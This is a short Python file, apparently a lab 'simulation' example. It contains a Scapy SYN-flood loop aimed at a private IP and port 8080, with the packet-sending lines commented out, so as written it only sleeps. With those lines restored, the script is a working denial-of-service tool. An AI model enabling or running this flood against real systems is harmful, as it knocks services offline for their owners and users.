# ddos_simulation.py (Scapy Example)
from scapy.all import *
import time

target_ip = "192.168.1.100"  # Target server IP
target_port = 8080            # Target port (e.g., HTTP)

# Craft SYN packets to simulate a SYN flood
def ddos_attack():
    while True:
        #ip_packet = IP(dst=target_ip)
        #syn_packet = TCP(dport=target_port, flags="S")
        #send(ip_packet/syn_packet, verbose=False)
        time.sleep(0.01)  # Send packets in a loop with a small delay

if __name__ == "__main__":
    ddos_attack()
